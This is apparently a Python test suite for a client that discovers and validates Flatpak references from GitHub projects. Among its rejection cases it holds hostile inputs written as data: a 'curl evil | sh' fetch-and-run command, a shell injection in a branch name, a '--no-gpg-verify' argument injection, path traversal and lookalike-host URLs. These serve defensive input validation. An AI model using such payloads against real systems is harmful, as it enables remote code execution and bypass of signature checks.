import base64
import configparser
import hashlib
import json
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch
from urllib.error import HTTPError
from agp.core import Client, DiscoveryError, parse_project, pages_url, public_fingerprint, parse_reference, installation_check
from agp import APP_ID

# Chave sintética para testes do leitor de identificação, não para assinatura.
BODY = b'\x04\x00\x00\x00\x01\x01' + b'public-test-material'
KEY = bytes([0xc6, len(BODY)]) + BODY
PROJECT = parse_project('https://github.com/example/demo')
COMMIT = 'a' * 40
REF_URL = PROJECT.pages + 'Demo.flatpakref'

def reference(**changes):
    values = {'Name':'io.example.Demo','Branch':'stable','Title':'Demo','Url':PROJECT.pages+'repo/',
              'IsRuntime':'false','GPGKey':base64.b64encode(KEY).decode(),'SuggestRemoteName':'example-demo',
              'RuntimeRepo':'https://dl.flathub.org/repo/flathub.flatpakrepo'}
    values.update(changes)
    return ('[Flatpak Ref]\n'+'\n'.join(f'{k}={v}' for k,v in values.items())+'\n').encode()

class ParsingTest(unittest.TestCase):
    def test_project(self):
        self.assertEqual(parse_project(PROJECT.github+'.git').full_name, 'example/demo')
        for value in ('http://github.com/a/b','https://github.com.evil/a/b','https://user@github.com/a/b','https://github.com/a/b/tree/main','https://github.com/a/b?x=1','https://github.com/a/..','https://github.com/a/b%2fc'):
            with self.subTest(value=value), self.assertRaises(DiscoveryError): parse_project(value)

    def test_pages_boundary(self):
        self.assertEqual(pages_url(PROJECT, REF_URL), REF_URL)
        for value in ('http://example.github.io/demo/a','https://evil.github.io/demo/a','https://example.github.io/demolition/a','https://example.github.io/demo/../secret','https://example.github.io/demo/%2e%2e/a','https://example.github.io/demo/%252e%252e/a','https://localhost/demo/a','https://example.github.io/demo/a?x=1'):
            with self.subTest(value=value), self.assertRaises(DiscoveryError): pages_url(PROJECT,value)

    def test_fingerprint_v4(self):
        expected=hashlib.sha1(b'\x99'+len(BODY).to_bytes(2,'big')+BODY).hexdigest().upper()
        self.assertEqual(public_fingerprint(KEY),expected)

    def test_fingerprint_v6_and_legacy_header(self):
        body=b'\x06'+BODY[1:]
        self.assertEqual(public_fingerprint(bytes([0xc6,len(body)])+body), hashlib.sha256(b'\x9b'+len(body).to_bytes(4,'big')+body).hexdigest().upper())
        self.assertEqual(public_fingerprint(bytes([0x98,len(BODY)])+BODY),public_fingerprint(KEY))

    def test_real_release_public_key(self):
        root=Path(__file__).resolve().parents[1]
        armor=(root/'security/release-key.asc').read_text().splitlines()
        encoded=''.join(line for line in armor if line and not line.startswith(('-----','=')) and ':' not in line)
        key=base64.b64decode(encoded)
        self.assertEqual(public_fingerprint(key),(root/'security/release-fingerprint.txt').read_text().strip())

    def test_invalid_keys(self):
        for value in (b'',KEY[:-1],b'not-a-key',bytes([0xc5,len(BODY)])+BODY,bytes([0xc6,224])+BODY,KEY+KEY,bytes([0xc8,len(BODY)])+BODY,b'x'*131073):
            with self.subTest(value=value[:8]),self.assertRaises(DiscoveryError): public_fingerprint(value)

    def test_reference(self):
        raw=reference(); result=parse_reference(PROJECT,COMMIT,REF_URL,raw)
        self.assertEqual(result.reference,raw)
        self.assertEqual(result.reference_sha256,hashlib.sha256(raw).hexdigest())
        self.assertEqual(result.fingerprint,public_fingerprint(KEY))
        self.assertEqual(result.remote_name,'example-demo')

    def test_invalid_references(self):
        for changes in ({'GPGKey':''},{'GPGKey':'$$'},{'Name':'../../bad'},{'Url':'https://evil.example/repo/'},{'Branch':'master; touch x'},{'SuggestRemoteName':'--no-gpg-verify'},{'IsRuntime':'true'},{'RuntimeRepo':'https://unknown.example/runtime.flatpakrepo'},{'Exec':'curl evil | sh'}):
            with self.subTest(changes=changes),self.assertRaises(DiscoveryError): parse_reference(PROJECT,COMMIT,REF_URL,reference(**changes))
        for raw in (b'[Flatpak Ref]\nName=io.example.Demo\nName=io.example.Other', b'\xff', b'[DEFAULT]\nGPGKey=x\n[Flatpak Ref]\nName=x'):
            with self.assertRaises(DiscoveryError): parse_reference(PROJECT,COMMIT,REF_URL,raw)

    def test_health_requires_real_context(self):
        with tempfile.TemporaryDirectory() as folder:
            path=Path(folder)/'info'
            self.assertEqual(installation_check(path)['status'],'development')
            path.write_text('[Application]\nname='+APP_ID+'\n')
            self.assertEqual(installation_check(path)['status'],'installed')
            path.write_text('[Application]\nname=org.gnome.Sdk\n')
            self.assertEqual(installation_check(path)['status'],'development')

class FakeClient(Client):
    def __init__(self,descriptor=True): self.descriptor=descriptor; self.calls=[]
    def fetch(self,url,project,api=False):
        self.calls.append(url)
        base='https://api.github.com/repos/example/demo'
        if url==base: return json.dumps({'full_name':'example/demo','private':False,'default_branch':'main'}).encode()
        if url==base+'/commits/main': return json.dumps({'sha':COMMIT}).encode()
        if '/contents/' in url:
            if not self.descriptor: raise HTTPError(url,404,'missing',None,None)
            data=json.dumps({'schema_version':1,'flatpakref_url':REF_URL}).encode()
            return json.dumps({'encoding':'base64','content':base64.b64encode(data).decode()}).encode()
        if url==PROJECT.pages: return b'<a href="Demo.flatpakref">Instalar</a>'
        if url==REF_URL: return reference()
        raise AssertionError('Unexpected fetch: '+url)

class DiscoveryTest(unittest.TestCase):
    def test_descriptor_and_fallback(self):
        for descriptor in (True,False):
            client=FakeClient(descriptor)
            origin=client.discover(PROJECT.github)
            self.assertEqual(origin.project_commit,COMMIT)
            self.assertEqual(origin.application_id,'io.example.Demo')
            self.assertTrue(any('ref='+COMMIT in url for url in client.calls))

    def test_does_not_execute_remote_code(self):
        with patch('subprocess.run',side_effect=AssertionError('must not execute')):
            self.assertEqual(FakeClient().discover(PROJECT.github).reference,reference())

    def test_uses_canonical_project_case(self):
        client=FakeClient()
        original=client.fetch
        def fetch(url,project,api=False):
            if url=='https://api.github.com/repos/Example/Demo':
                return b'{"full_name":"example/demo","default_branch":"main"}'
            return original(url,project,api)
        client.fetch=fetch
        self.assertEqual(client.discover('https://github.com/Example/Demo').reference_url,REF_URL)

    def test_rate_limit(self):
        with patch.object(Client,'fetch',side_effect=HTTPError('url',403,'limit',None,None)):
            with self.assertRaisesRegex(DiscoveryError,'limitou'): Client().discover(PROJECT.github)

    def test_no_ambiguous_reference(self):
        client=FakeClient(False); original=client.fetch
        def fetch(url,project,api=False):
            if url==PROJECT.pages: return b'<a href="A.flatpakref"></a><a href="B.flatpakref"></a>'
            return original(url,project,api)
        client.fetch=fetch
        with self.assertRaisesRegex(DiscoveryError,'única'): client.discover(PROJECT.github)

    def test_non_object_descriptor_fails_cleanly(self):
        client=FakeClient();original=client.fetch
        def fetch(url,project,api=False):
            if '/contents/' in url:
                return json.dumps({'encoding':'base64','content':base64.b64encode(b'[]').decode()}).encode()
            return original(url,project,api)
        client.fetch=fetch
        with self.assertRaisesRegex(DiscoveryError,'metadados inválidos'):
            client.discover(PROJECT.github)

    def test_https_redirect_blocked(self):
        from agp.core import _Redirects
        from urllib.request import Request
        redirects=_Redirects(lambda url: pages_url(PROJECT,url))
        with self.assertRaises(DiscoveryError): redirects.redirect_request(Request(REF_URL),None,302,'',{},'http://localhost/private')

    def test_changed_project_is_rejected(self):
        client=FakeClient(); original=client.fetch
        def fetch(url,project,api=False):
            if url=='https://api.github.com/repos/example/demo': return b'{"full_name":"another/project"}'
            return original(url,project,api)
        client.fetch=fetch
        with self.assertRaisesRegex(DiscoveryError,'canônico'): client.discover(PROJECT.github)
